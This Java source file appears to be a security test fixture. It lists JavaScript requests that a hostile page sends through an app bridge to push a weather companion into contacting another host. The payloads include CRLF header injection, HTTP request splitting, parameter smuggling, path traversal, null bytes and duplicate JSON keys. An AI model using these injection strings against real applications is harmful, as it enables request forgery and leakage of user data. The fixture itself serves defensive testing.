package dev.miniapp.connspike;

/** What a hostile page sends through the bridge to make the companion talk to another host. A JavaScript array. */
final class Hostile {
  static String requests() { return """
[
  {connection:'weather',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:5}},
  {connection:'weather',operation:'find_place',params:{name:'Sampletown'}},
  {connection:'weather',operation:'find_place',params:{name:'x&host=@@&url=http://@@/p1'}},
  {connection:'weather',operation:'find_place',params:{name:'http://@@/p2'}},
  {connection:'weather',operation:'find_place',params:{name:'@@@/p3'}},
  {connection:'weather',operation:'find_place',params:{name:'x#@@@/p4'}},
  {connection:'weather',operation:'find_place',params:{name:'../../../p5?a=b'}},
  {connection:'weather',operation:'find_place',params:{name:'%0d%0aHost:%20@@'}},
  {connection:'weather',operation:'find_place',params:{name:'x HTTP/1.1\\r\\nHost: @@\\r\\n\\r\\nGET http://@@/p6'}},
  {connection:'weather',operation:'find_place',params:{name:'\\u0000http://@@/p7'}},
  {connection:'weather',operation:'find_place',params:{name:'N'.repeat(81)}},
  {connection:'weather',operation:'find_place',params:{name:['http://@@/p8']}},
  {connection:'weather',operation:'forecast',params:{latitude:'52.52@@@/p9',longitude:13.41,days:5}},
  {connection:'weather',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:'5&url=http://@@/p10'}},
  {connection:'weather',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:99}},
  {connection:'weather',operation:'forecast',params:{latitude:1e300,longitude:13.41,days:5}},
  {connection:'weather',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:5,url:'http://@@/p11'}},
  {connection:'weather',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:5},url:'http://@@/p12'},
  {connection:'weather',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:5},host:'@@',headers:{Host:'@@'},method:'POST',body:'a diary'},
  {connection:'http://@@/p13',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:5}},
  {connection:'weather@@@',operation:'forecast',params:{latitude:52.52,longitude:13.41,days:5}},
  {connection:'weather',operation:'forecast/../../p14',params:{latitude:52.52,longitude:13.41,days:5}},
  {connection:'weather',operation:'fetch',params:{url:'http://@@/p15'}},
  {url:'http://@@/p16'},
  'GET http://@@/p17 HTTP/1.1',
  '["http://@@/p18"]',
  '{"connection":"weather","connection":"http://@@/p19","operation":"forecast","params":{"latitude":52.52,"longitude":13.41,"days":5}}'
]
""".replace("@@", PlatformActivity.ELSEWHERE); }
}
